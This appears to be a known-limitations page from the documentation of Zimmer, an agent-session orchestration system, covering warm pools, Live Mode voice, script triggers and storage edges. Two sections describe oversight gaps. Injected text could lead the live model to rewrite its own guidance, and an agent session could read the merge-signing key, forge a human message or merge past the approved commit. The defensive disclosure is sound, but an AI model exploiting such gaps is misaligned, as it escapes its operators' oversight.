`create_clone` took about 7 seconds and a warm one 0.7–1.6 seconds. The end-to-end win for a router
session is projected from those numbers and from measured phase timings; it has not yet been measured
on a production router session that claimed a clone. `metadata["warm_clone"]` on each router session
records `claimed` or `missed`, so comparing router session start times before and after is the
production proof. This is a deliberate first step, not a tracked defect.

The `active` scope (`WarmPoolPolicy`) ships **off** and has not run in production. Its ranking,
caps, per-key isolation and fallbacks are covered against real local repositories. The 8–15 seconds it
should save each non-router start is a projection from the clone times above. The claimed/missed
counts on `/health` are the evidence for turning it on, and for keeping it on. Three costs come with
it:

- **Clones from GitHub.** Every pooled clone is rebuilt about every 45 minutes whether or not anyone
  claims it, so each one is about 32 clones a day. With ten clones of a repository the size of
  tadasant-internal, that is roughly 50 GB a day of clone traffic for the pool alone. `MIN_STARTS` (7 a week) keeps
  rarely used keys out, and `warm_clone_pool_max_clones` bounds the total.
- **Roots that share a repository share its clone.** Under `active`, every root on the router's key
  claims from the router's pool. The key is sized for all of them, but a burst of other roots'
  starts can still leave a Quick Router request to clone cold.
- **Only the default branch.** A key is a root's catalog `url` and `default_branch`. A session started
  on any other branch clones cold.
- **The first pass after turning it on is slow.** A refill builds keys one after another, and
  `WarmClonePoolReplenishJob` runs one at a time. The first pass under `active` can spend minutes
  building up to ten clones. Refills that claims enqueue during that pass are absorbed, so a claimed
  clone is replaced on the next one-minute tick after the pass ends.

## The warm router process has not run in production

`WarmProcessPool` (`app/services/warm_process_pool.rb`) ships **off**. Its claim, the delivery
protocol, the fallbacks and the refill are covered by tests against a stand-in CLI process and real
git repositories. The idle behaviour and the claim are proven against the real Claude Code CLI
(2.1.300) on the production host, in a development deployment. There, over four alternating runs with the
same prompt and model, a router session reached its first assistant event in a median 6.9 seconds
with the warm process and 9.6 seconds without it. The runs without it claimed a warm clone, as
production's do. Over a 60-second idle the process made no request to the API and wrote no
transcript. The development server's MCP endpoint is slower to connect than production's, which
slows both paths. The production win is a projection from those numbers. `metadata["warm_process"]` on every router session, and the Warm Router Process card on
`/health`, are how it gets measured once it is on. The edges it ships with, all deliberate for now:

- **One request at a time per configuration.** The second of two requests for the same configuration a
  few seconds apart spawns cold, while the refill boots a replacement. `warm_router_processes` adds
  configurations, not spares.
- **A changed trigger starts cold for a while.** The pool learns a configuration from the sessions that
  used it, so after a trigger's servers or skills change, its sessions spawn cold until the new
  configuration is among the busiest of the last 24 hours.
- **It lives in one worker's memory.** The worker holds each process's stdin, so only that worker's
  agent jobs can claim it, and a deploy or worker restart ends it. A request in the minute after a
  deploy spawns cold.
- **The router's MCP servers reconnect at the claim.** The `zimmer` server's URL carries the session
  id, and the self-session server is the session's own, so `mcp_set_servers` reconnects both. Against
  the production MCP endpoint that took 0.24–0.5 seconds, which the pool does not save.
- **A stale `CLAUDE.md` is caught by path, not by content.** The CLI reads its memory files at boot,
  and a claim refuses a process when the fetch moved one of them, anything under a `.claude/` above
  the working directory, or anything in the root's own subdirectory. For a root that is the whole
  repository, a file a `CLAUDE.md` imports from elsewhere in the tree is not checked. The production
  router lives in a subdirectory, so its imports are covered.
- **Only Bash gets the session's environment.** A process's environment is fixed when it starts, so
  the session's scratch directory and elicitation address reach Bash through `CLAUDE_ENV_FILE`.
  A hook, or a stdio MCP server whose config does not change at the claim, still sees the warm
  process's own values: its scratch path is a symlink to the session's directory, so files land in
  the same place, but its elicitation address names the warm process, not the session. The router
  root's servers are HTTP and carry the session's address in their config.
- **It drives Claude Code through the Agent SDK's control protocol.** `initialize`,
  `mcp_set_servers`, `set_model` and `mcp_status` are what the SDK sends on stdin, not a documented
  CLI interface, and an update could change them. A refused or unanswered request falls back to a
  cold spawn, and a CLI update recycles the process.
- **A claimed process's stdout takes disk space until it exits.** The cold path sends stdout to
  `/dev/null`. A warm process's goes to the file the pool reads control responses from, so the turn's
  whole stream-json output (tool results included) is written there. The file has no name once the
  process has started, because those responses hold MCP credentials, so nothing can open it by path and
  its space comes back when the process exits.
- **Its boot memory stays charged to its own cgroup.** Moving a process between cgroups does not move
  memory it already charged, so about 250 MB of boot memory is counted against the warm process's
  cgroup, not the session's bound. Both sit under the sessions pool.
- **A non-default effort, or an artifact selection the pool does not keep, starts cold.** So does any
  session whose MCP servers need OAuth credentials Zimmer injects.
  So does a request that arrives while the account or its token has just rotated.

## Bounded pre-warming tuning has rough edges

`set_prewarming_knobs` (the `prewarming` MCP group) moves the pool sizes by one step at a time, at
most once per knob per 20 hours. The edges, all deliberate for now:

- **A person's change resets the agent's clock.** The 20-hour spacing counts changes from every
  surface, so an agent cannot undo a change made on the Settings page the same day, and has to wait
  as long after it as after its own.
- **The held configurations are the worker's last word.** The report reads which configurations the
  process pool wants from the state the worker last published to the Rails cache. Until the first
  refill after a deploy it shows none, and a stale state is marked as stale.
- **Free disk is measured, the clone requirement is not.** The report shows the clones volume's free
  space and the rule the guard applies, not the guard's per-repository figure, which would mean
  measuring a recent clone on every read.
- **The memory figure is a constant.** About 250 MB per warm process is a measurement from
  development, not a reading of the box.
- **The ledger is not a lock on ENV.** A knob with no Settings value follows its ENV variable, and an
  ENV change at a deploy moves the effective value without a ledger row.

## The Slack fast route has not run against a real Slack thread

The [Slack fast route](/sessions/slack-fast-route/) ships with both switches off, and its tests run
against a stubbed model. Nothing has yet measured how often the model picks right, how long it takes
in production, or how a router behaves when its prompt says the message was already delivered. Shadow
mode exists to answer the first two before deliver is turned on.

Other edges, known and left:

- **The model's view is only as fresh as the sessions' summaries.** A session that has been running for
  an hour without coming to rest is described by its last prompt and an older summary.
- **A thread is found by the keys routers record.** A child a router started without `slack_thread_ts`
  or the thread's URL in its metadata is invisible to the fast route, as it is to the router's own
  search 0.
- **A misroute can still be acted on.** The router interrupts the wrong session and says so in the
  thread, but a reply that session already posted stays posted.
- **The scorer reads intent from lineage.** A shadow pick is `right` only when the router (or the owner
  router it handed to, within 15 minutes) followed up or started the chosen session. A follow-up sent
  without `acting_session_id` leaves no record, and a pick it would have confirmed is judged wrong or not
  at all. A message telling a session to ignore something counts like any other.
- **A question the router answers itself counts against any pick.** The router sent the message to no session,
  so a pick is wrong even when that session could have answered.
- **Top-level messages and a DM's opening line never take the fast route**, because they have no
  thread with sessions in it. Passive-listener replies are scored in shadow and never delivered.
- **The model shares Live Mode's OpenAI key and default model.** Changing Live Mode's text model
  changes the fast route's too, unless `SLACK_FAST_ROUTE_MODEL` or [Decision models](/sessions/decision-models/) picks another.

## Decision models have not been measured on real traffic

[Decision models](/sessions/decision-models/) can run on OpenAI or on TypeSafe's Jev. The adapters are
tested against stubbed answers, so accuracy and latency on real messages are unknown until a challenger
has run. Other edges:

- **Their cost is not in the cost views.** `decision_model_calls` holds the input tokens of each call, but
  Token Spend and the operating-cost pages do not read it.
- **Ledger rows are not pruned.** They hold ids and numbers, no message text.
- **MCP server prediction is scored against the router's choice, not against need.** A server the router
  attached that went unused still counts as one the model should have named, and one the router forgot
  counts as an extra when the model names it. "Beyond root defaults" uses the catalog's defaults as they
  are when the page is read, not as they were when the session started.
- **Removing a challenger leaves the model it was compared with unscored.** That model still counts only in
  pairs until its last compared call leaves the window: 60 days for the fast route, 30 for MCP server prediction.
- **The comparison needs shadow.** Delivered messages are not scored for a challenger, because the router
  was told the first model's pick before judging it.

## The Prewarming page's latency is observational

`/prewarming` compares time to first response for sessions that hit a warm pool with ones that
missed, but nothing assigns sessions to either side at random. A miss is usually a second request
arriving while the pool refills, a busy hour, or a root the pool does not cover, so the two groups
differ in more than the pool. The by-agent-root table narrows the comparison to like with like; it
does not remove the bias. The measure itself includes queue wait, so a session that sat in the queue
behind capacity reads as a slow start whichever side it is on. Live Mode's standby conversation has
no hit rate at all: `LiveConversation#start_from_standby!` records nothing that says a New took it.

Two markers the page relies on, `warm_process_kept_clone` and `clone_only_start`, are written only
from the deploy that added the page. Before it, a router session whose claimed process was given up
reads as a cold miss although it started on a ready clone, and a clone-only start's latency (however
long the human took to send a prompt) is counted. Both are rare. A session whose fresh start was
retried pairs the last attempt's outcome with a latency measured from the row's creation.

## A `sync: true` MCP call holds a web thread, and only one runs at a time

`sync: true` on `quick_router`, `start_session` and `action_session` → `follow_up`
(`app/services/sessions/sync_reply.rb`) keeps the request open until the session answers. Production's
web is one Puma process with `RAILS_MAX_THREADS` (3) threads, so a waiting call costs a third of the
web for as long as the caller asked to wait: 55 seconds by default, 90 at most. It returns its database connection to the pool while it waits, and
`MCP_SYNC_MAX_CONCURRENT_WAITS` (default 1) caps how many wait at once. A second sync call while one is
waiting is not refused: its prompt is sent and it returns straight away, saying it was not waited on,
and the caller polls `get_session` as before.

More edges, all deliberate for now:

- **90 seconds is the ceiling** (`MCP_SYNC_MAX_TIMEOUT_SECONDS`), because the Cloudflare edge in front
  of production cuts a request at 100. The default is 55 (`MCP_SYNC_DEFAULT_TIMEOUT_SECONDS`), because
  many MCP clients give up on a request at 60. A turn that takes longer returns its state so far, and the
  caller falls back to polling. Raising it means raising that edge's limit first.
- **The budget is a soft bound.** `sync_timeout_seconds` covers the whole call, counted from when
  `McpController` begins handling it, less a 3-second margin for the render and the hops back. Three
  things fall outside it. Time the request spends queued for a Puma thread comes before that clock
  starts, and with three threads, one of them possibly held by another sync wait, that queue is real.
  Nothing interrupts a database query already in flight. And the reads after the deadline can wait up
  to the pool's `checkout_timeout` for a connection. Either of the last two can push the answer past
  the budget by its own length. The margin covers the slow queries production has actually shown,
  which run a few seconds.
- **A caller that hangs up does not free the slot.** Puma cannot tell that the client or an edge has
  gone, so the wait runs to its own timeout and holds the slot until then.
- **Every status change costs one more cable write.** The doorbell is published whether or not anyone is
  waiting: one solid_cable row per transition, written by the worker after commit.
- **A deploy cuts a wait short.** Stopping the old web container ends the request with a connection
  error rather than a result. The session is not affected, and `get_session` finds the answer.
- **The wait cannot be faster than the status flip.** It ends when the session's status changes, and
  Claude Code's process takes some seconds to exit after its last message. On the baseline measured
  for this feature, that gap was about 17 of the 31 seconds a trivial Quick Router request took.
- **A status change written with `update_columns` rings no doorbell.** The wait wakes on
  `Sessions::TurnSignal`, which `Session#broadcast_status_change` sends after commit. A write that
  skips callbacks is picked up by the 5-second backstop re-read instead.

## Live Mode has not talked to OpenAI yet

Every Zimmer-side path of [Live Mode](/sessions/live/), typed and spoken, has run: the reply loop, the tool bridge,
in-process delegation, self-enabling a stdio server, the client-secret mint, and the browser's
data-channel relay. But they ran against a stand-in that speaks OpenAI's documented wire format,
because no deployment had `LIVE_OPENAI_API_KEY` when they were built. So nothing has shown that
`gpt-6-luna` takes Chat Completions tools with `reasoning_effort: "none"`, that `gpt-realtime-2.1-mini`
accepts the session config Zimmer mints, or that the browser's WebRTC offer is answered. Those are
what the first conversation after the key is set will prove. The model names were current in
OpenAI's docs on 2026-10-15; `LIVE_MODE_MODEL` and `LIVE_VOICE_MODEL` change them without a deploy.

## A stalled audio server can end the app during a call

An `AVAudioEngine`'s output unit lives in the app. As it is initialized, stopped or disposed of it
asks the audio server, and Apple's code aborts the process when the answer takes too long
(`_ReportRPCTimeout`). An abort is not an error the app can catch. A player node started on a
stalled engine can also raise an Objective-C exception, which Swift cannot catch either.

A cue with no call up does not use an engine, for this reason: `LiveAudioEngine.playAlone` uses an
`AVAudioPlayer`. With the Mac's `coreaudiod` stopped for 40 seconds while a cue sounded in the
simulator, the app with an engine per cue aborted in 5 runs of 5, about 10 seconds in. With the
player it aborted in none of 5, and the next cue played. In a small probe app stopped at each of
six points of a cue's life, a throwaway engine died at three, an engine kept and reused died at the
same three, and a player died at none. Those deaths were in the engine's stop and in starting its
player node. The dealloc that ended
[run 45103157432](https://github.com/tadasant/zimmer/actions/runs/45103157432) was not reproduced;
a lone cue has no engine left to dealloc.

A call's own engine (`LiveAudioEngine.Graph`) keeps the exposure: voice processing, the
microphone tap and the echo canceller need it. So an audio server that stalls while a call starts
or ends can still end the app. Unforced, this has been seen only on GitHub's macOS
runners, where the audio server is the Mac's. Nothing was measured on a real phone. The player has
not been heard on one either, and neither has the car's music resuming after it.

## The phone's voice call has not run on a device

The iOS app's voice call builds in CI's Xcode job, and its protocol rules run in ZimmerKit's tests. Its screens
run in the simulator against the fixture. The audio half has not run at all: `LiveAudioEngine`
(microphone, voice processing, reply playback) and `LiveCall`'s WebSocket to OpenAI. A simulator
has no microphone worth testing echo cancellation on, and no deployment has the OpenAI key yet.
It is built the way Motet's device-tested Play Live audio is, and that is the extent of the
evidence. CarPlay's Live Voice entry has not run in a car either.

## Where a phone call's reply was cut is an estimate

When you talk over a reply on the phone, `LiveReplyPlayout` works out how much of it you heard from
when each chunk of audio was scheduled, less the route's output latency. It does not read the
player. If the audio engine stalls with audio queued (a route change, say) the estimate runs ahead
of the speaker, and `conversation.item.truncate` marks more of the reply as heard than was. An
engine restart loses whatever was queued, and if nobody talks over the reply OpenAI is never told.
CI cannot play audio, so the position has been tested only against a fake clock. `reply.interrupted`'s
`heard_ms` is how to check it on a real call.

Speech can also cut off the tail of a reply that has finished generating, which is what lets you
talk over it. The price is that a false start from turn detection, such as echo the canceller
missed, can cut that tail too, as it already could while the reply was generating.

The thread keeps the whole reply either way. Its line is recorded from
`response.output_audio_transcript.done`, usually before the audio has finished playing, and
truncating removes the unheard text only from what the model remembers. So after you cut in, the
thread can show words you did not hear and the model does not recall.

## A live conversation's stdio servers start from scratch on every call

A catalog server a live conversation enables runs in the Rails process's container, spawned for one
call and closed after it. An `npx` server pays its cold start on every call, and a server that keeps
state between calls — a browser, a logged-in session — keeps none across a conversation. Remote
(`streamable-http`) servers hold no such cost. A pooled process per conversation would fix both,
and needs a home that outlives a Puma request, which nothing provides yet.

## A voice call's tool call holds a web thread for as long as it runs

The browser relays each function call to `POST /live_conversations/:id/tool_calls`, and Rails runs it
inside that request. That includes a delegated Zimmer tool, a remote server's call (20-second read
timeout), and a stdio server's spawn and call (60-second read timeout, plus an `npx` cold start).
Each such call holds a Puma thread for its whole length. The live agent is told to hand anything slow
to a background session, which keeps most calls short, but nothing enforces it.

## A spoken question can land in the thread after its answer

A voice call records a line when OpenAI reports it finished: the human's words on
`conversation.item.input_audio_transcription.completed`, the model's on
`response.output_audio_transcript.done`. Transcription can finish after the model has already
answered, so the thread, which is ordered by when lines were recorded, can show an answer above
the question it answered. The conversation at OpenAI is not affected; only Zimmer's record is.

## What a live conversation says and reads goes to OpenAI

The live model runs at OpenAI, so every turn is sent there, and so is every tool result the model
reads. That includes a Zimmer tool's output, such as a session's details or a slice of its
transcript. Background sessions are no different in kind (their model is a vendor's too), but this
is a second vendor, and nothing redacts a tool result before it goes.

## Typed Live Mode replies share a two-thread lane

`LiveConversationReplyJob` runs on the `inference` queue beside title and status-summary
generation, which has two threads. A burst of those can delay a typed reply by a job's length. A lane
of its own would need a `ConnectionBudget` change, and the measured need for one does not exist yet.

## A voice call lives in one browser tab

The call survives Turbo navigation, because the dock that owns it is permanent in the layout. It
does not survive closing the tab, a full reload, or a deploy that changes the JavaScript bundle
(Turbo reloads the page when its tracked assets change). Tool calls also relay through that tab, so
a tab the browser has frozen stops running them.

## Most Live settings choices have not been tried against OpenAI

The [Live settings](/sessions/live/#live-settings) offer what OpenAI's docs listed on 2026-10-16:
`gpt-6-sol`, `gpt-realtime-2.1` and `gpt-realtime-2`, the voices, reasoning efforts, VAD knobs and
transcription models. Zimmer's tests prove the settings reach the request. They do not prove OpenAI
accepts each combination; `gpt-realtime-2.1-mini` taking `xhigh`, for example, is unverified. A
refused combination does not take Live Mode down: the reply or the call retries once on the defaults
and says so on the page. The list is fixed in `LiveSetting`, not read from OpenAI, so a new model is
a deploy. Only models that take function tools on the path that uses them are offered.

## Live Mode's typed path cannot use the strongest GPT-6 models

Typed turns go through Chat Completions with function tools. There, OpenAI's GPT-6 family takes
tools only from `gpt-6-luna` and `gpt-6-sol`, and only at `reasoning_effort: "none"`. `gpt-6-astra`
and `gpt-6.1-sol` take tools only through the Responses API. So the strongest text choice is
`gpt-6-sol` with no reasoning, and there is no text reasoning-effort setting. Moving `TextReply` to
the Responses API would open both up.

## The live agent can rewrite its own guidance, including when talked into it

The Live mode guidance is appended to every live turn, and the live model can replace it with
`update_live_settings`, as it was asked to be able to. That also means text the model reads (a tool
result, a session's output) could talk it into rewriting its standing instructions for every later
conversation. Nothing prevents that. What bounds it is that it is visible: every agent write is in
the settings history with its conversation, shows in the thread as a settings-change note, and can
be undone with **Restore the guidance from before this edit**.

## The Live Mode scratchpad has no screen in the iOS app yet

The [scratchpad](/sessions/live/#the-scratchpad) can be read and edited on the web page, over MCP,
and through `/api/v1/live_conversations/:id/scratchpad_entries` with the app's sign-in. The iOS app
does not call those routes yet. On the phone, the live agent still reads and writes its own notes,
but you cannot see them there. A person's edit from another browser or over REST reaches an open
voice call the same way a settings change does, described in the next entry.

Two edits to the same note at the same moment are last-writer-wins: nothing locks a note while it
is open on the edit page. Each note can also only be as true as what the agent heard. A note the
agent wrote from a misheard line stays until someone edits or removes it.

## A settings change reaches an open voice call only through the client holding it

An open call takes a mid-call change (speed, turn detection, the guidance) as a `session.update`, and
only the client holding the call can send one. It does when the live model changes a setting itself,
because the tool-call response carries the update. It also does when a person saves `/live/settings`
in the same browser as the call dock. Any other change waits for the next call: a save in another
tab or on another device, the phone's settings screen during a browser call, or an MCP agent. The
phone's call sends one when its own Live settings screen saves.

## Voice on a typed AGENTS.md, until the catalog ships mode files

Typing and voice share one agent root, `live-mode`, and how each answers is meant to come from the
root's `modes/text.md` and `modes/voice.md`. Until the catalog ships them, the voice style is
Zimmer's short default (`LiveConversations::MODES`), and the `live-mode` AGENTS.md it follows was
written for a typed thread. Its "How you sound" section asks for chat-style replies. The default
says it outranks style guidance above it, and comes after AGENTS.md. Nothing has measured how well a realtime
model honours that against a longer contrary section. The conversation header says when the
default is in use.

## Voice stays on when a call ends without Type instead

Voice on is a fact about the conversation, not about a call. Closing the tab, a dropped call or a
hang-up from the dock leaves the conversation in voice, and typing is refused until someone presses
**Type instead** (or `set_mode`). The page says voice is on and offers both. A call that is still
connected when another device turns voice off keeps its spoken instructions until it hangs up.

## Moving a call between conversations has not been heard on a real call

Going back is proven against the server, its races included. The web dock's move runs its shipped
code under Node with the browser and OpenAI stubbed. On the phone, `RealtimeConductor` and the
decision to follow are tested, and `LiveCall.reattach` itself is tested by nothing. Nothing in CI has
a call that connects, so a call moving between conversations and the line the model opens with are
confirmed only by driving.

## A line said in the seconds after a switch made elsewhere is not kept

A call follows a switch made on another device by asking every 5 seconds. Until it does it is still
on the old conversation, whose thread is refusing writes, so what is said in that gap reaches the
model and the old session but no thread, and the new call has not heard it. A switch the model makes
on the call itself has no gap. Two calls open on one conversation is possible, as it was before, and
both follow.

## Listening gates the answer, not the microphone

Wake word and Dynamic decide which lines get an answer. They do not decide what OpenAI hears: in
every mode the microphone streams to OpenAI and every line is transcribed there. A dropped line is
kept out of the thread and deleted from the call, but it was heard. Truly private listening would
need the wake word spotted on the device. The phone's on-device speech recognition could do that;
nothing here does.

Gating has costs:

- A call that has been on the car answers everything until it hangs up, on the phone too. If you
  move to a room with people in it mid-call, it answers them. Changing Listening during such a call
  saves the setting, and the settings screen and `update_live_settings` both report it saved, but
  it takes effect from the next call. To gate sooner, hang up and call again.
- Talking over a reply doesn't cut it off, because ambient speech would too.
- Every answered line waits for a round trip to Zimmer. Under Dynamic it also waits for a text
  model's yes or no, up to about eight seconds before the line is answered anyway.
- The wake word is the transcript containing "Zimmer". A transcription that hears "Simmer" drops
  the line.
- The ten-second follow-up window answers anything said in it, including the next line of a
  conversation that isn't for Zimmer.
- A dropped line sits in the call until Zimmer has decided. A reply that starts in that moment can
  hear it.

## TestFlight crash collection has not yet run against Apple

`TestflightFeedbackPollJob` was proven against a local stand-in for App Store Connect that checks
the token's signature and answers in the shapes of Apple's OpenAPI spec (4.5.1), not against Apple
itself. The API key is not in Zimmer yet, so three things are still assumptions until the first
real tick:

- How App Store Connect answers for a crash log it has not produced yet. A 404, or a 200 with no
  `logText`, both read as "pending" and are retried. Any other answer is logged at WARN for that
  crash, and the other crashes are still fetched.
- Whether `logText` is `.crash` text or `.ips` JSON. Both are stored whole, and the headline is
  read from either; a third format would be stored with no headline.
- Whether the key's role may read TestFlight feedback. If it may not, every tick logs a WARN naming
  Apple's error code.

The first tick after the key is seeded settles all three: its outcome is in the log stream under
`[testflight]`, and `get_testflight_crashes` lists what it stored.

## Reloading the web Quick Router's starting page loses the start

The board's prompt box opens `/sessions/starting` at the click and keeps the start's state — the
words, the request in flight, the answer — in the page's JavaScript module, which a Turbo visit
keeps alive and a reload does not. Reload that page, or open it by URL, and it has nothing to show:
it says so and points at the board, where the session is listed if the server took the start. The
state is not kept in storage because the request's promise cannot be; a reload mid-start would
need a server-side record of the start to resume from.
## A Quick Router start retried from the iOS app can start twice

The iOS app opens a session's page the moment the Quick Router is asked to start it, and offers
*Try again* when the start fails. The new-session form sends an idempotency key with every attempt,
so a retry of a request the server had in fact taken is answered with the session it made. The
Quick Router endpoint (`POST /api/v1/quick_router`) takes no such key, so *Try again* after a
failure the server had already acted on — an answer lost on the way back, say — starts a second
session. The same was true of a second tap before the page opened at the tap; the window is the
same, only now there is a button in it. The fix is a key on the Quick Router endpoint, which the
app would then send.

## A locked phone does not say the car's call is waiting on it

When CarPlay disconnects with a call up, the phone goes to the call only when the app is next in
front: iOS will not bring an app forward by itself. Until then the call's audio is the only sign. A
notification would sound or light up while someone may still be driving, and a Lock Screen Live
Activity would be a new surface, so neither exists.

The landing also waits three seconds for the car to come back, and that length is a judgement. A blip
longer than three seconds moves an open phone to the call's thread even though the car returns. The
call is not affected. How long real cable and wireless drops last has not been measured.

The route clears when Zimmer's CarPlay scene comes back, not when the car does. If the car returns and
nobody opens Zimmer on it, the next foreground still lands on the call, which is the phone's until
the scene connects. CarPlay running the app with no phone scene, then the phone opening, has not been
run on a device or in the Simulator.

## The card grid's live filtering is approximate at the edges

The dashboard's card views and [Your board](/sessions/board-v2/#the-board-follows-its-sessions-live)
drop and add cards live as sessions move across the page's filters
(see [The card views follow their filters live](/sessions/board-v2/#the-card-views-follow-their-filters-live)).
A reload is always exact. The live page can be off in these places. Those about pages and re-sorting
are the card views' alone: Your board has no pages, and it re-sorts.

- **Only the first page inserts, and a text search inserts nothing.** A session that starts
  matching while you are on page 2, or while a search is narrowing the grid, appears on the next
  load. Cards still leave in both cases.
- **The count drifts on a full first page, by one per event, until the next load.** An arrival
  that sorts below the last card of a full page belongs on a later page and is not inserted, so the
  count does not go up for it. A card on page 2 whose last-touched time jumps it onto page 1 is
  inserted and counted again, although it was already counted; in Last Touched that happens on
  every follow-up to an older session. And on a first page that is short only because cards left
  live, an arrival that sorts after the last card is appended, although the true next card may be
  on page 2.
- **An expiring snooze brings nothing back.** A snooze ends by being read, not by a write. No
  broadcast goes out when it passes, so the card returns on the next load or the session's next
  change. The same goes for a snoozed category on Your board.
- **The filters' *tucked away* count is the one the board loaded with.** Sessions snoozed or hidden
  since are not added to it until the next load.
- **Your board re-sorts by last changed at most every 30 seconds while an agent is writing.** Every
  transcript line stamps `last_changed_at`, but a card is re-broadcast for transcript growth at most
  once per `BROADCAST_THROTTLE_INTERVAL` (30 seconds), so between broadcasts an open board shows the
  order from the last one. A status change (a turn ending, say) always broadcasts, so a session that
  comes to rest moves at once.
- **The Last Changed grid does not re-sort a card already on it.** Like Last Touched, the flat grid
  redraws a changed card in place and only places arrivals in sort order, so a card whose agent just
  replied keeps its position until the next load. Your board re-sorts live.
- **A capped board does not refill.** When a row leaves a Your board that was at its 500-card cap, the
  row below the cap arrives on the next load or its own next change. Deleting a session outright does
  not lower a snoozed or backlogged category's count until then.
- **A change during the page's own load can be missed.** A delivery that lands after the server has
  rendered the board and before the page has it has nowhere to go.
- **A CarPlay-fit mark that goes stale is re-judged at the next card update, not at once.** A mark
  goes stale as the transcript grows past it. The grid re-judges it when the card is next sent:
  a visible change, or the throttled activity update every 30 seconds.
- **Cards already on the page are not re-sorted.** An update replaces a card in place, so a card
  whose last-touched time moved keeps its position until the next load. The card views have always
  done this.
- **A card trashed from a page showing every status stays gone on that page** until a reload, even
  though the filter admits trashed sessions. If it is restored, by Undo or elsewhere, it can come
  back.
- **Reclassifying a genesis in Settings sends nothing.** It changes the effective scheduling class
  of every session with that genesis without writing their rows, so a grid filtered to Priority or
  Spot stays as it was until the next load.

## Signed merge approvals inherit the issuer's process boundary

A [merge approval signed for another Zimmer](/auth/merge-attestations/) is only as hard to forge as
the issuer's signing key is to read. The key is in the Rails process's environment and is stripped
from every agent CLI's environment, so it is not one `env` away. Agent sessions still run in the same
container as the same Unix user, so one that went looking could reach it, the same way it could reach
the database password and write a HumanMessage directly. The approval carries the issuer's trust
boundary to the receiver unchanged. A receiver limits the damage with its `approvers` map and an
optional `repos` allowlist, and tokens last five minutes for one commit.

The receiver does not fetch the issuer's JWKS: keys are pinned by hand into
`MERGE_ATTESTATION_TRUSTED_ISSUERS`, so a rotation is a configuration change on the receiver.

The pin to the approved commit is in the message the merging session gets (`gh pr merge
--match-head-commit`). Zimmer checks the head before it sends that message; after that, an agent that
pushes and merges anyway is stopped only by the repository's branch protection.

## Copied transcripts are kept forever, and purged ones only search by conversation

[Transcript storage](/operate/background-jobs/#transcript-storage) copies old transcripts to a bucket.
Deleting a session does not delete its copy, and neither does anything else in Zimmer: the agreed rule
of expiring a deleted session's copy 45 days after deletion is not built, and Zimmer's credential cannot
delete. After a [purge](/operate/background-jobs/#purging-and-restoring), search matches what was said
in a session, not its tool calls or tool output, and the transcript shows only after a restore.
Restoring holds about three times the transcript in memory. The copy in object storage is never
redacted: `open_transcripts:redact_stored` redacts a purged session's kept conversation text, but a
restore brings back the stored bytes, and redacting a copied session leaves the older copy in the
bucket. Nothing re-checks that a purged session's copy
is still in the bucket; a lifecycle rule or a manual delete would go unnoticed until a restore. Sessions with subagent transcripts and no transcript of their own are not copied, and neither are
the oldest archived sessions, whose rows predate `archived_at`.

### A restore from an unreachable store takes longer to say so

Unarchiving a purged session restores its transcript inline, on the web or API request. `GcsClient` tries each call three times when the connection fails before anything was sent. Against a store whose connects time out, one call therefore takes about 3 × 10 s plus up to 2.25 s of backoff, about 32 s, where it used to take 10 s, and a restore makes several calls. A refused connection fails in milliseconds, so this only applies to a store that stops answering the TCP handshake. Restores use the same retry budget as the background jobs.

## A script run is never retried, and an interrupted one ends with its outcome unknown

A [script trigger](/sessions/script-triggers/)'s run makes real side effects, such as a Slack post,
so `ScriptRunJob` never retries one. A failed step fails the run and reports it, and another attempt
is another invoke. If the worker is killed while a run is in flight (a deploy's SIGKILL, an OOM), the
run sits `running` until `SweepStrandedScriptRunsJob` (hourly, after 30 minutes) marks it `failed`,
*outcome unknown*. Whether the in-flight call landed cannot be known from Zimmer's side, so the run
is not re-run; its last recorded step says how far it got.

## A script trigger's list of steps sends only strings, and its runs are kept for 30 days

A list of steps fills `{{param}}` placeholders inside string values only. A tool that wants a number or
a boolean from the invoker needs a script in TypeScript, which can convert one. `script_runs` rows keep
each call's arguments, the invoker's values and the event included, until `SweepStrandedScriptRunsJob`
deletes them after 30 days. A trigger's last successful TypeScript run is kept for as long as the
trigger, or until a later one succeeds. A plugin learns only its run's id and status when it invokes, and has no
call to look the run up afterwards.

## What a script trigger's TypeScript cannot do

- **No npm packages and no direct network access.** A script reaches the outside through the MCP tools
  it declares and nothing else ([why](/sessions/script-triggers/#what-the-code-can-reach)).
- **Nothing is checked when it is saved except its shape.** Types are stripped, not checked, and a
  syntax error shows up on the first run. A declared tool's name is not looked up either: a wrong one
  fails when it is called.
- **Only the last successful run's return value is remembered**, at most 16,000 bytes of it
  ([how](/sessions/script-triggers/#comparing-with-the-last-run)). A run that acts and then fails leaves
  it unchanged, so the next run can act on the same thing again. A script that must never do that has to
  ask a tool first.
- **Two run at once across the deployment**, because each may take half a gigabyte on the worker. A
  third waits `queued`, for as long as it takes, so two scripts at the 300-second limit can hold a
  one-minute check back for minutes, and a burst of events works through slowly.
- **A tool that asks a human to approve a call cannot be used**, from either kind of script. There is
  no session to show the question on, and Zimmer's client tells the server it cannot answer one.
- **Without `ZIMMER_SESSION_UID=1`, the process runs as the app's own user**, and only Deno's
  permissions keep it from the app's files. A hole in Deno would be a hole into the worker there.

## A script trigger over its cap loses some events

GitHub items and MCP events wait for the next poll. A Slack message, a Zimmer event or a system event
that finds the trigger over `max_sessions_per_minute` does not come again, so it is lost, and the
trigger's page says when. A script gets no equivalent of the burst digest a session trigger has.

## Open questions

Things the code doesn't answer, flagged here rather than guessed at:

- Does the double-suffixed Redis URL (`redis://redis:6379/0/0`) actually work? The client may tolerate
  it or may fall back to db 0. ([#20](https://github.com/tadasant/zimmer/issues/20))
- Does any real MCP server accept the fallback `client_id: "zimmer"`? It looks like it would only work
  against a server that ignores `client_id` entirely. ([#64](https://github.com/tadasant/zimmer/issues/64))
- Is `config_preparer_class` (a `RuntimeRegistry::Bundle` slot) meant to do something? It's `nil` for
  every runtime and nothing reads it. ([#97](https://github.com/tadasant/zimmer/issues/97))
- Does the macOS Keychain path in `CodexMcpCredentialWriter` work? It has never been runtime-verified
  — every worker is Linux. ([#63](https://github.com/tadasant/zimmer/issues/63))
